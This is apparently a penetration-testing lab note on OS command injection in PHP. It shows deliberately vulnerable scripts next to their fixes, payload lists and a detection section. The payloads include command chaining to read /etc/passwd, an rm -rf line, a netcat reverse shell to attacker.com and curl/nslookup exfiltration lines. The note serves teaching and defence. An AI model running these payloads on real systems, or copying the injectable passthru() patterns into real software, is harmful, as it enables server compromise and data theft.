# OS Command Injection Example

## os-command-injection.php

```bash
vim os-command-injection.php
```

```php
<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>OS Command Injection</title>
</head>
<body>
  <pre>
<?php
// Check if 'path' parameter is present in the HTTP request (GET or POST)
if (isset($_REQUEST['path'])) {
    // Construct a shell command by concatenating the fixed command "ls -lh" with user input
    $cmd = "ls -lh " . $_REQUEST['path'];

    // Execute the constructed shell command and output the raw results directly to the HTTP response
    passthru($cmd);
}
?>
  </pre>
</body>
</html>
```


### Description:

- The code checks for a user-supplied parameter named `path`.
- It directly appends the `path` value to the command string `ls -lh `.
- The command is executed via `passthru()`, which streams output to the page.
- No validation or sanitization is performed on the user input.
- This leaves the server open to OS command injection, where an attacker can inject malicious commands through the `path` parameter.

### Payloads:

1. Normal directory listing:
    - `http://192.0.2.31/web-pentest/os-command-injection.php?path=/var/log`
    - Lists contents of `/var/log` directory.

2. Empty input:
    - `http://192.0.2.31/web-pentest/os-command-injection.php?path=`
    - Runs `ls -lh` with no path, listing current directory.

3. Listing a home directory:
    - `http://192.0.2.31/web-pentest/os-command-injection.php?path=/home`
    - Lists contents of `/home` directory.

4. Relative path:
    - `http://192.0.2.31/web-pentest/os-command-injection.php?path=../php/upload`
    - Lists contents of a relative path `../php/upload`.

5. Command injection using pipe:
    - `http://192.0.2.31/web-pentest/os-command-injection.php?path=/|id`
    - The command executed becomes:

```bash
ls -lh /|id
```

- This pipes the output of `ls -lh /` into `id`, running the `id` command and showing user info.

6. Command injection using semicolon:
    - `http://192.0.2.31/web-pentest/os-command-injection.php?path=/;id`
    - The command executed:

```bash
ls -lh /;id
```

Lists root directory and then runs `id`, showing user identity and groups.


### Important:

- Payloads with `|` (pipe) and `;` (semicolon) demonstrate how attackers can chain commands to run arbitrary commands on the server.
- Such unchecked concatenation is the core of the OS command injection vulnerability.
- The attacker can replace `id` with any other malicious command to compromise the server.

## os-command-injection-2.php

```bash
vim os-command-injection-2.php
```

```php
<!DOCTYPE html>

<html>
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>OS Command Injection</title>
</head>
<body>
  <pre>
<?php
if (isset($_REQUEST['path'])) {
    // Replace semicolons in user input with spaces, attempting to prevent command chaining
    $cmd = "ls -lh " . str_replace(';', ' ', $_REQUEST['path']);
    // Execute the constructed command and output the result
    passthru($cmd);
}
?>
  </pre>
</body>
</html>
```

### Description

- The PHP code checks for a `path` parameter in the request.
- It uses `str_replace(';', ' ', $_REQUEST['path'])` to replace semicolons (`;`) with spaces in the input.
- This is an attempt to block one common injection vector where attackers use `;` to separate commands.
- However, this mitigation is incomplete because other shell metacharacters like `|` or `&&` remain exploitable.
- The code then runs the command with `passthru()`, showing raw command output on the webpage.
- Since no full input validation or escaping is done, the vulnerability to OS command injection remains.

Note: Proper prevention involves validating input against strict whitelists and using escaping functions like `escapeshellarg()`, or better yet, avoiding shell commands with user input altogether.

### Payloads

1. Basic directory listing without injection:

- Lists contents of `/var/log`.

```bash
?path=/var/log
```

2. Using pipe character to chain commands (bypasses semicolon filtering):

- Runs `ls -lh /` and pipes output to `id`, which returns the user identity.

```bash
?path=/ | id
```

3. Using double ampersand to chain commands:

- Runs `ls -lh /` and then runs `id` if the first command succeeds.

```bash
?path=/ && id
```


4. Using backticks or \$() command substitution:

- Executes `ls -lh /` plus runs `id` through command substitution.

```bash
?path=/ $(id)
```


5. Combined injection replacing semicolons with spaces but exploiting other metacharacters:

- Creates a file `/tmp/hacked.txt` on the server.

```bash
?path=/ | echo hacked > /tmp/hacked.txt
```

### Summary

- The code replaces only `;` with space, so other shell metacharacters like `|`, `&&`, backticks, and `$()` still allow full command injection.
- Attackers can exploit these to execute arbitrary commands despite the partial filtering.

These payloads demonstrate why replacing only semicolons is insufficient to prevent OS command injection.

## os-command-injection-3.php

```bash
vim os-command-injection-3.php
```

```php
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>OS Command Injection</title>
</head>
<body>

<pre>

<?php

if (isset($_REQUEST['path'])) {

    // Check if 'path' contains any of the characters ; (semicolon), | (pipe), & (ampersand)
    if (!preg_match('/\;|\||\&/', $_REQUEST['path'])) {

        // If none of these characters are present, construct the command safely
        $cmd = "ls -lh " . $_REQUEST['path'];

        // Execute the command and output the result
        passthru($cmd);

    } else {
        // If disallowed characters are found, output an error message
        echo "Error";
    }
}

?>

</pre>

</body>
</html>
```

### Description

This code attempts to mitigate OS command injection by restricting user input from containing common shell metacharacters used for command chaining or piping (`;`, `|`, `&`). If any of these characters appear in the input parameter `path`, the script refuses to execute the command and instead prints an error message. However, this basic validation is not foolproof and should be complemented by better input sanitization or safer command execution methods.

This `os-command-injection3.php` code improves the previous versions by adding a basic input validation check using a regular expression to prevent some common shell metacharacters:

- It checks if the `path` parameter is provided in the request.
- It then validates the input with `preg_match('/\;|\||\&/', $_REQUEST['path'])`.
- If the input contains any of the characters: semicolon (`;`), pipe (`|`), or ampersand (`&`), it outputs `"Error"` and does not execute the command.
- If none of those characters are present, it constructs the shell command as `"ls -lh " . $_REQUEST['path']` and executes it using `passthru()`, outputting the result.


### Key points:

- The code attempts to block major shell metacharacters that enable command chaining or piping.
- This helps prevent some command injection attempts that rely on `;`, `|`, and `&`.
- However, this validation is still incomplete:
    - It does not block other potential characters or techniques that could be used to inject commands, such as backticks `````, `$()`, or other OS-specific shell characters.
    - The regex does not anchor or enforce strict input format; attackers might bypass it through encoding or other means.
    - No escaping or sanitization is performed on the input—it is directly concatenated to the command.


### Summary:

While this is a better attempt at filtering common dangerous shell metacharacters, the code is not fully secure against OS command injection. More comprehensive input validation, sanitization (like `escapeshellarg()`), or avoidance of shell command execution with user input is necessary for robust protection.

### Payloads

1. Empty path:

- Runs `ls -lh ` with no argument, listing the current directory.

```bash
http://192.0.2.31/web-pentest/os-command-injection.php?path=
```

2. Normal directory listing:

- Lists contents of `/home`.

```bash
http://192.0.2.31/web-pentest/os-command-injection.php?path=/home
```

3. Injection with pipe:

- Runs `ls -lh /` and pipes output to `id`, showing user identity; bypasses simple `;` replacement.

```bash
http://192.0.2.31/web-pentest/os-command-injection2.php?path=/|id
```

4. Injection with newline and concatenation:

```bash
http://192.0.2.31/web-pentest/os-command-injection3.php?path=.%20%0A%20cat%20/etc/passwd
```

- The `%0A` `\n`  is a URL-encoded newline / new command separator, so the command becomes:

```bash
ls -lh .
cat /etc/passwd
```

- This bypasses the regex since newline is not filtered, allowing execution of `cat /etc/passwd`.
5. Another injection with newline and `id`:

```http
http://192.0.2.31/web-pentest/os-command-injection3.php?path=.%20%0A%20id
```

Executes:

```bash
ls -lh .
id
```

#### Key Takeaways

- URL-encoded newline `%0a` can be used to inject new commands in some vulnerable shells, bypassing simple regex filters on `;`, `|`, and `&`.
- Partial input validation like in `os-command-injection3.php` can be defeated with newlines or other unfiltered characters.
- Proper defense requires thorough and whitelist-based validation, strong sanitization, or avoiding shell executions with user input entirely.

These payload examples illustrate how injected commands can be concatenated or separated to escalate exploitation despite partial defenses.

## os-command-injection-4.php

```bash
vim os-command-injection-4.php
```

```php
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>OS Command Injection</title>
</head>
<body>

<pre>

<?php

if (isset($_REQUEST['path'])) {
    // Escape the user input to safely use it as a shell argument
    $cmd = "ls -lh " . escapeshellarg($_REQUEST['path']);

    // Uncomment the next line for debugging the exact command executed
    // echo $cmd . "<br />";

    // Execute the command and output the raw result
    passthru($cmd);
}

?>

</pre>

</body>
</html>
```


### Explanation:

- The script checks if the `path` parameter is provided in the request.
- It uses `escapeshellarg()` to escape any potentially dangerous characters in the input, wrapping it safely as a shell argument.
- The command `ls -lh` is concatenated with the escaped argument to list the directory contents securely.
- `passthru()` executes the command and streams the raw output back to the user.
- This approach greatly reduces the risk of OS command injection by preventing user input from being interpreted as additional commands or arguments.

This is a strong mitigation technique compared to earlier vulnerable code that concatenated raw user input directly into command lines.

### Payload

1. Simple path - safe usage:

```bash
?path=/var/log
```

Effect: Lists contents of `/var/log`.

2. Attempt to inject additional command using semicolon:

```bash
?path=/var/log;id
```

Effect: Input is escaped as:

```bash
'/var/log;id'
```

The shell treats it as a literal directory name containing `;id`, so no additional commands execute. Likely results in error or empty listing.

3. Attempt injection with pipe:

```bash
?path=/var/log|id
```

Effect: Escaped as:

```bash
'/var/log|id'
```

No command injection occurs; shell treats as a literal path with special characters.

4. Attempt with command substitution:

```bash
?path=$(id)
```

Effect: Escaped as:

```bash
'$(id)'
```

Again, treated as literal string, no command run.

5. Using newline `%0a` for injection:

```bash
?path=/var/log%0Aid
```

Effect: Escaped as:

```bash
'/var/log
id'
```

Newline inside quotes is literal; no injection.

### Summary

- `escapeshellarg()` wraps the argument in single quotes and escapes `'` inside it, so shell metacharacters lose their special meaning.
- This prevents standard OS command injection payloads from succeeding.
- However, it does not sanitize for semantic errors (e.g., passing nonsensical directory names) or the behavior of the command itself interpreting arguments with special meaning (rare for `ls`).
- Best practice includes input validation alongside escaping.

## os-command-injection-5.php

```bash
vim os-command-injection-5.php
```

```php
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>OS Command Injection</title>
</head>
<body>

<pre>

<?php

if (isset($_REQUEST['ip'])) {

    // Dangerous: directly concatenating user input into shell command without sanitization
    $cmd = "ping -c 4 " . $_REQUEST['ip'];

    passthru($cmd);

}

?>

</pre>

</body>
</html>
```


### Vulnerability Explanation

- The script takes the `ip` parameter from the request and directly appends it to the `ping -c 4` command.
- No input validation or escaping is performed to sanitize or restrict user input.
- An attacker can easily supply malicious input containing shell metacharacters to inject and execute arbitrary commands.
- For example, `?ip=8.8.8.8; cat /etc/passwd` will execute the ping command and then output the contents of `/etc/passwd`.
- This can lead to full remote code execution, data leakage, or system compromise with the permissions of the web server.


### Common Attack Payloads

- `8.8.8.8; whoami` — Runs `ping -c 4 8.8.8.8` and then `whoami`
- `127.0.0.1 | id` — Pipes output to `id`
- `127.0.0.1 && ls -la` — Runs `ls -la` if ping succeeds
- `127.0.0.1; nc -e /bin/sh attacker.com 4444` — Reverse shell (if netcat available)


### How to Fix / Mitigate

- Use PHP’s `escapeshellarg()` to escape the user input before concatenation.
- Implement input validation, for example by validating the IP using `filter_var` with `FILTER_VALIDATE_IP`.
- Avoid shell command execution when possible, or use native PHP functions or libraries to perform required functionality.
- Restrict dangerous PHP functions via `disable_functions` in `php.ini` if practical.


### Secure Example

```php
if (isset($_REQUEST['ip'])) {
    $ip = $_REQUEST['ip'];
    if (filter_var($ip, FILTER_VALIDATE_IP)) {
        $cmd = "ping -c 4 " . escapeshellarg($ip);
        passthru($cmd);
    } else {
        echo "Invalid IP address.";
    }
}
```



### References

- [OS Command Injection Explained — PortSwigger](https://portswigger.net/web-security/os-command-injection)
- [OWASP Command Injection](https://owasp.org/www-community/attacks/Command_Injection)
- [PHP Manual - escapeshellarg()](https://www.php.net/manual/en/function.escapeshellarg.php)

### Payload

1. Ping a valid IP address (normal use):

```bash
?ip=8.8.8.8
```

2. Inject an additional command with semicolon:

```bash
?ip=8.8.8.8;id
```

Executes `ping -c 4 8.8.8.8` and then runs `id` to get user info.

3. Use pipe to chain commands:

```bash
?ip=8.8.8.8|whoami
```

Runs ping and pipes output to `whoami`.

4. Use double ampersand to conditionally execute:

```bash
?ip=8.8.8.8&&ls -la
```

Runs `ping` and, on success, runs `ls -la`.

5. Execute reverse shell (if netcat available):

```bash
?ip=8.8.8.8;nc -e /bin/sh attacker.com 4444
```

Starts a reverse shell connection (requires `nc` and listener on attacker side).

6. Command substitution:

```bash
?ip=$(id)
```

Executes `id` and injects its output into the ping command (likely will fail but can leak info).

### Summary

These payloads exploit the lack of input validation and escaping, allowing an attacker to inject arbitrary shell commands through the vulnerable `ip` parameter. Always validate and sanitize inputs, and escape shell arguments to prevent such injections.

## os-command-injection-6.php

```bash
vim os-command-injection-6.php
```


```php
<?php

if (isset($_REQUEST['ip'])) {

    // Basic regex to check if the 'ip' parameter matches IPv4 format: four octets separated by dots, each 1-3 digits
    if (preg_match('/^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$/m', $_REQUEST['ip'])) {

        $cmd = "ping -c 4 " . $_REQUEST['ip'];

        passthru($cmd);

    } else {

        echo "Invalid IP Address";
    }

}

?>
```

### Analysis of the Regex

- `/^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$/m` checks that input contains exactly four groups of 1 to 3 digits separated by dots.
- It does not validate the numeric ranges of each octet (0–255). So, inputs like `999.999.999.999` would incorrectly pass validation.
- It does not prevent other OS command injection vectors beyond format enforcement.
- The `m` (multiline) modifier is unnecessary here, as input should be a single line.


### Recommendations for Stronger IP Validation

- Use PHP’s built-in `filter_var()` with `FILTER_VALIDATE_IP` to accurately validate IP addresses:

```php
if (filter_var($_REQUEST['ip'], FILTER_VALIDATE_IP)) {
    $cmd = "ping -c 4 " . escapeshellarg($_REQUEST['ip']);
    passthru($cmd);
} else {
    echo "Invalid IP Address";
}
```

- This validates both IPv4 and IPv6 formats and rejects invalid IPs.
- Also use `escapeshellarg()` to safely escape the IP for shell use, preventing injection.


### Summary

- The current regex only checks format loosely and can allow invalid or malicious input.
- It’s better to rely on standard IP validation functions and escape arguments for shell safely.
- Combining strong input validation with `escapeshellarg()` greatly reduces OS command injection risk in this scenario.


### References

- [Stack Overflow: Regex for IPv4 addresses](https://stackoverflow.com/questions/5865817/regex-to-match-an-ip-address)
- [PHP filter_var() manual](https://www.php.net/manual/en/function.filter-var.php)
- [OWASP Command Injection Prevention](https://owasp.org/www-community/attacks/Command_Injection)

### Payload

Here are example payloads that could be used to test or exploit the `os-command-injection-6.php` script with its current regex validation on the `ip` parameter:

1. Valid IPv4 address (should pass):

```http
?ip=198.51.100.1
```

2. Invalid but regex-valid IPs (octets out of range, still pass):

```http
?ip=999.999.999.999
```

```http
?ip=256.300.888.999
```

These will pass the regex but are not valid IPs.

3. Attempt command injection with semicolon (should be rejected due to regex):

```http
?ip=198.51.100.1;id
```

Rejected — contains `;` and fails regex.

4. Attempt injection with pipe (rejected):

```http
?ip=198.51.100.1|id
```

5. Attempt injection with newline (working):

```http
?ip=198.51.100.1%0Aid
```

6. Bypass using encoded characters or extra whitespace (likely rejected):

```http
?ip= 198.51.100.1
```

### Summary

- The regex only enforces format loosely and allows out-of-range octets.
- The regex blocks common metacharacters like `;`, `|`, `&` because they break the IPv4 digit-dot pattern.
- Inputs passing the regex but with invalid IPs cause logic issues, though not direct injection.
- Combining this regex with `escapeshellarg()` and `filter_var()` is advised to improve security.

## os-command-injection-7.php

```bash
vim os-command-injection-7.php
```

```php
<!DOCTYPE html>

<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>OS Command Injection</title>
</head>
<body>

<form action="os-command-injection-7.php" method="POST">
    IP Add:<input type="text" name="ipadd"><br />
    <input type="submit" name="ping" value="ping">
</form>

<pre>

<?php
if (isset($_REQUEST['ipadd'])) {
    // Basic regex to validate IPv4 format (does not check number ranges)
    if (preg_match('/^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$/m', $_REQUEST['ipadd'])) {
        // Dangerous: directly concatenating user input into shell command
        $cmd = "ping -c 4 " . $_REQUEST['ipadd'];
        passthru($cmd);
    } else {
        echo "Invalid IP Address";
    }
}
?>

</pre>

</body>
</html>
```

## Explanation

- This script displays a form that accepts an IP address (`ipadd`).
- When submitted, it validates if the input roughly matches the IPv4 format (four groups of 1-3 digits separated by dots).
- If valid, it runs the `ping` command concatenating the user input without escaping.
- This leads to an **OS command injection vulnerability**, as attackers can inject additional commands.
- For example, submitting `127.0.0.1; id` would execute `ping -c 4 127.0.0.1` and then run the `id` command.

## Security Considerations

- The IP validation regex does not verify the numeric range of the octets.
- The user input should be properly escaped before passing to shell commands using `escapeshellarg()`.
- Stronger input validation using `filter_var()` with `FILTER_VALIDATE_IP` is recommended.

## Secure Approach Example

```php

if (isset(\$_POST['ipadd'])) {
\$ip = $_POST['ipadd'];
    if (filter_var($ip, FILTER_VALIDATE_IP)) {
$cmd = "ping -c 4 " . escapeshellarg($ip);
passthru(\$cmd);
} else {
echo "Invalid IP Address";
}
}

```

This approach prevents command injection and ensures the IP is valid.

### Payload

```http
ipadd=1.1.1.1%250Aid&ping=ping
ipadd=1.1.1.1%0Aid&ping=ping
ipadd=127.0.0.1%0Aid&ping=ping
```
#### Explanation of Payloads:

- `%0A` is the URL-encoded newline character (`\n`).
- `%250A` is double encoded; it decodes first to `%0A`, then to a newline.
- Newline characters split the injected input into separate shell commands.


#### How these payloads work:

1. The application executes:

```bash
ping -c 4 1.1.1.1
id
```

2. The newline injects a second command after the ping.
3. This bypasses simple filters that only block `;` or `|`.
4. It allows arbitrary command execution on the target system.

#### Additional Common Payload Patterns

- Use of `&&`, `||` to chain commands conditionally:
`?ipadd=127.0.0.1&&id`
- Use of backticks or `$()` for command substitution:
`?ipadd=127.0.0.1$(id)`
- Using command separator with comments:
`?ipadd=127.0.0.1;id #`

#### Important Notes:

- Newline injection (`%0A`) is a subtle but powerful technique to bypass naïve filters.
- Proper input validation (e.g., with `filter_var()` in PHP) and escaping (`escapeshellarg()`) are critical.
- Avoid direct shell command execution with untrusted input when possible.

References for more payloads and understanding:

- [PortSwigger OS Command Injection](https://portswigger.net/web-security/os-command-injection)
- [PayloadsAllTheThings - Command Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/Command%20Injection/)

These payloads are widely used during penetration testing to identify and exploit OS command injection vulnerabilities.

## os-command-injection-8.php

```bash
vim os-command-injection-8.php
```

```php
<!DOCTYPE html>

<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>OS Command Injection</title>
</head>
<body>

<form action="os-command-injection-8.php" method="POST">
    IP Add:<input type="text" name="ipadd"><br />
    <input type="submit" name="ping" value="ping">
</form>

<pre>

<?php
if (isset($_REQUEST['ipadd'])) {
    // Basic regex for IPv4 format validation - does NOT validate octet ranges
    if (preg_match('/^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$/', $_REQUEST['ipadd'])) {
        // Vulnerable to OS command injection - user input concatenated directly into shell command
        $cmd = "ping -c 4 " . $_REQUEST['ipadd'];
        passthru($cmd);
    } else {
        echo "Invalid IP Address";
    }
}
?>

</pre>

</body>
</html>
```

## Explanation

- The script accepts an IP address input from a POST form.
- It validates the IP format roughly using a regex pattern matching four segments of numbers separated by dots.
- It executes `ping` using the unsanitized user input directly in the shell command.
- This exposes the script to OS command injection vulnerabilities.

### Payload

- Inject additional commands after an argument using a semicolon to chain commands:

```bash
; id
```

```bash
; ls -la
```

- Use pipes to chain commands:

```bash
| whoami
```

```bash
| cat /etc/passwd
```

- Use logical operators:

```bash
&& whoami
```

```bash
&& rm -rf /tmp/*
```

- Inject newline (line feed) characters encoded as `%0a` or double-encoded `%250a` to break commands into multiple:

```bash
%0a id
```

```bash
%250a whoami
```

- Use command substitution:

```bash
$(whoami)
```

```bash
`cat /etc/passwd`
```

- Out-of-band data exfiltration payloads through DNS or HTTP (blind injection):

```bash
; nslookup attacker.com
```

```bash
; curl http://attacker.com/`whoami`
```

- Encoded examples combined:

```bash
127.0.0.1%0Aid
```

```bash
127.0.0.1;curl%20http://attacker.com
```



#### Important Reminder:

For any code executing shell commands with user input:

- Always **validate inputs** using strict whitelists or filters (`filter_var()` for IPs).
- Use **escaping functions** like `escapeshellarg()` in PHP to safely quote arguments.
- Avoid shell command execution with user-provided data where possible.


#### Reference Payload Source:

- [PayloadsAllTheThings - Command Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/Command%20Injection/)
- [PortSwigger OS Command Injection](https://portswigger.net/web-security/os-command-injection)
- [OWASP Command Injection Attack](https://owasp.org/www-community/attacks/Command_Injection)

## os-command-injection-9.php

```bash
vim os-command-injection-9.php
```

```php
<!DOCTYPE html>

<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>OS Command Injection</title>
</head>
<body>

<h1>OS Command Injection</h1>

<form action="os-command-injection-9.php" method="POST">
  <label for="cmd">Run OS Command:</label>
  <select name="cmd" id="cmd">
    <option value="date">Date</option>
    <option value="free -h">Free</option>
    <option value="uptime">Uptime</option>
  </select>
  <br><br>
  <input type="submit" name="run" value="run">
</form>

<?php
if (isset($_POST['run'])) {
    // Directly executing selected command from user input without validation or escaping
    $cmd = $_POST['cmd'];
    passthru($cmd);
}
?>

</body>
</html>
```

### Explanation
- The script presents a form with a dropdown of predefined commands (`date`, `free -h`, `uptime`).
- When submitted, it takes the selected `cmd` value and executes it directly using `passthru()`.
- Although the commands are limited by the dropdown, if the form or the POST request is manipulated, arbitrary commands could be injected and executed.
- There is **no validation or escaping** of the `cmd` parameter, which means it could potentially be exploited if an attacker crafts a custom POST request.

### Security Considerations
- Ideally, commands should be strictly validated or predefined commands handled server-side without exposing raw input.
- Use of whitelists and rejecting unknown input values is critical.
- Avoid passing user-controllable input directly to shell execution functions.

## os-command-injection-10.php

```bash
vim os-command-injection-10.php
```

```php
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>OS Command Injection</title>
<style>
    body {
        font-family: Arial, sans-serif;
        background-color: #f9f9f9;
        margin: 40px;
        color: #333;
    }
    h1 {
        color: #2c3e50;
        border-bottom: 2px solid #2980b9;
        padding-bottom: 10px;
    }
    form {
        margin-top: 20px;
        margin-bottom: 30px;
    }
    label {
        font-weight: bold;
        font-size: 1.1em;
    }
    select {
        padding: 8px;
        font-size: 1em;
        margin-left: 10px;
        border-radius: 4px;
        border: 1px solid #ccc;
    }
    input[type="submit"] {
        margin-top: 15px;
        padding: 10px 20px;
        background-color: #2980b9;
        border: none;
        color: white;
        font-size: 1em;
        border-radius: 5px;
        cursor: pointer;
    }
    input[type="submit"]:hover {
        background-color: #3498db;
    }
    pre {
        background-color: #272822;
        color: #f8f8f2;
        padding: 15px;
        border-radius: 5px;
        font-size: 1em;
        width: 90%;
        overflow-x: auto;
    }
</style>
</head>

<body>
<h1>OS Command Injection</h1>

<form action="os-command-injection-10.php" method="POST">
  <label for="cars">Run OS Command:</label>
  <select name="cmd" id="cmd">
    <option value="1">Date</option>
    <option value="2">Free</option>
    <option value="3">Uptime</option>
  </select>
  <br><br>
  <input type="submit" name="run" value="run">
</form>

<?php
if (isset($_POST['run'])) {
    $cmd = $_POST['cmd'];
    $cmds = array('1', '2', '3');
    if (in_array($cmd, $cmds)) {
        echo "<pre>";
        if ($cmd === '1') {
            passthru('date');   // Shows current system date and time
        }
        if ($cmd === '2') {
            passthru('free -h'); // Displays human-readable memory usage
        }
        if ($cmd === '3') {
            passthru('uptime');  // Shows system uptime and load averages
        }
        echo "</pre>";
    }
}
?>

</body>
</html>
```

## Explanation

- The script provides a dropdown with numeric options to run predefined commands:  
  - `1` → `date`  
  - `2` → `free -h`  
  - `3` → `uptime`  
- The submitted value is checked against an allowed list (`$cmds`) to ensure it is valid.
- Based on the selected option, the corresponding shell command is executed using `passthru()`.
- This design **limits injected commands**, preventing arbitrary command execution.
- By using numeric options and verifying input before execution, this script mitigates OS command injection risks effectively.

## Security Considerations

- Using strict whitelisting of input values combined with predefined commands minimizes injection risk.
- Avoid passing raw user input as shell commands.
- Always validate and sanitize user inputs in any context involving system command execution.

## os-command-injection-11.php

```bash
vim os-command-injection-11.php
```

```php
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>OS Command Injection</title>
<style>
    body {
        font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
        background-color: #f4f6f8;
        color: #333;
        margin: 40px auto;
        max-width: 100%;
        padding: 20px;
        box-shadow: 0 0 15px rgba(0,0,0,0.1);
        border-radius: 8px;
    }
    h1 {
        color: #2c3e50;
        border-bottom: 3px solid #2980b9;
        padding-bottom: 10px;
        margin-bottom: 30px;
        font-size: 2.2rem;
        text-align: center;
    }
    form {
        margin-bottom: 30px;
        text-align: center;
    }
    label {
        font-weight: 600;
        font-size: 1.1rem;
        margin-right: 10px;
    }
    select {
        padding: 10px 15px;
        font-size: 1rem;
        border-radius: 4px;
        border: 1px solid #bbb;
        min-width: 180px;
    }
    input[type="submit"] {
        margin-left: 15px;
        padding: 10px 25px;
        font-size: 1rem;
        color: white;
        background-color: #2980b9;
        border: none;
        border-radius: 5px;
        cursor: pointer;
        transition: background-color 0.25s ease;
    }
    input[type="submit"]:hover {
        background-color: #3498db;
    }
    pre {
        background-color: #1e1e1e;
        color: #dcdcdc;
        padding: 15px 20px;
        border-radius: 8px;
        font-family: 'Courier New', Courier, monospace;
        font-size: 1rem;
        white-space: pre-wrap;
        word-wrap: break-word;
        max-height: 250px;
        overflow-y: auto;
        box-shadow: inset 0 0 10px rgba(255,255,255,0.05);
    }
</style>
</head>
<body>
<h1>OS Command Injection</h1>
<form action="os-command-injection-11.php" method="POST">
  <label for="cars">Run OS Command:</label>
  <select name="cmd" id="cmd">
    <option value="1">Date (Show current system date & time)</option>
    <option value="2">Free (Show memory usage)</option>
    <option value="3">Uptime (Show system uptime & load averages)</option>
  </select>
  <br><br>
  <input type="submit" name="run" value="Run Command">
</form>
<?php
if (isset($_POST['run'])) {
    $cmd = $_POST['cmd'];
    switch ($cmd) {
        case '1':
            echo "<pre>";
            passthru('date'); // Displays current date and time
            echo "</pre>";
            break;
        case '2':
            echo "<pre>";
            passthru('free -h'); // Displays memory usage in human-readable format
            echo "</pre>";
            break;
        case '3':
            echo "<pre>";
            passthru('uptime'); // Displays system uptime and load averages
            echo "</pre>";
            break;
        default:
            echo "<p style='color:red; font-weight:bold; text-align:center;'>Invalid command selected.</p>";
            break;
    }
}
?>
</body>
</html>

```

## Explanation

- This PHP script shows a dropdown form with options to run specific predefined OS commands (`date`, `free -h`, `uptime`).
- It reads the submitted value from `cmd` and uses a `switch` statement to execute the corresponding command.
- Each command is run with `passthru()` and the output is displayed inside a `<pre>` block.
- The `default` case handles invalid selections gracefully.
- This approach securely limits command execution to only authorized, predefined commands, reducing OS command injection risk.

## Security Notes

- By using a `switch` and specifically allowing only certain values, arbitrary commands cannot be injected.
- Never execute raw user input as a shell command; map inputs explicitly to safe commands.
- Always handle unexpected input to prevent unintended execution or errors.

## Detection

Command injection is the most detectable class in this module, because success requires the web server to do something it otherwise never does: **start a child process**.

- **Process lineage — the decisive signal.** A web server or PHP-FPM worker is not a shell. Alert on any process whose parent is `httpd`, `nginx`, `php-fpm`, `w3wp` or a Node process and whose image is `sh`, `bash`, `cmd.exe`, `powershell.exe`, `wget`, `curl`, `nc`, `python` or `perl`. On Linux this is auditd or eBPF; on Windows it is Sysmon Event ID 1. It fires on the *first successful injection*, needs no payload signature, and is nearly impossible to evade — the attacker's goal **is** the child process.

- **Shell metacharacters in parameters that feed a command.** `;`, `|`, `||`, `&&`, backticks, `$(...)`, newlines. Useful at the WAF, but treat it as corroboration rather than the primary rule: encoding, whitespace substitution (`${IFS}`) and wildcards defeat naive matching, and legitimate free-text fields carry these characters routinely.

- **Outbound connections from the web tier.** A web server initiating egress — DNS to an unfamiliar domain, an outbound TCP session, an HTTP fetch — is how blind injection is confirmed and how a payload is staged. Baseline what your web tier legitimately talks to; the list is short, which makes anomalies loud.

- **Reconnaissance command signatures.** The first commands after a foothold are near-universal: `whoami`, `id`, `uname -a`, `hostname`, `ifconfig`/`ip a`, `cat /etc/passwd`. Their appearance as children of a web process is confirmation of exploitation rather than probing.

- **Response-time outliers on a parameter.** Blind injection is confirmed with `sleep 10` or `ping -c 10`. A parameter whose response time jumps to a round number of seconds is being probed even when nothing is echoed back.

- **File writes in web-served directories.** Web shells land as new `.php`/`.aspx`/`.jsp` files under the document root. File-integrity monitoring on that tree is cheap and catches persistence.

> [!note]
> **What normal traffic looks like.** Some applications legitimately shell out — image conversion via ImageMagick, PDF generation, backup jobs, cron. Inventory those parent/child pairs and allow-list them specifically rather than disabling the rule; the allow-list is short and stable, and everything outside it is worth reading.

---

## Related
- [[OS-Command-Injection]] — sibling concept/overview note for this vulnerability class
- [[Blind-OS-Command-Injection-Example]] — sibling: the out-of-band/time-delayed variant of the injections demonstrated here
- [[Command-Injection-Payload]] — sibling payload reference complementing the inline payloads in this note
- [[File-Inclusion-Vulnerability]] — RFI can escalate to OS command execution; the two are frequently chained
- [[Code-Injection]] — sibling injection class that overlaps when injected input is interpreted as application-level code
- [[Web-Application-Penetration-Test]] — parent MOC
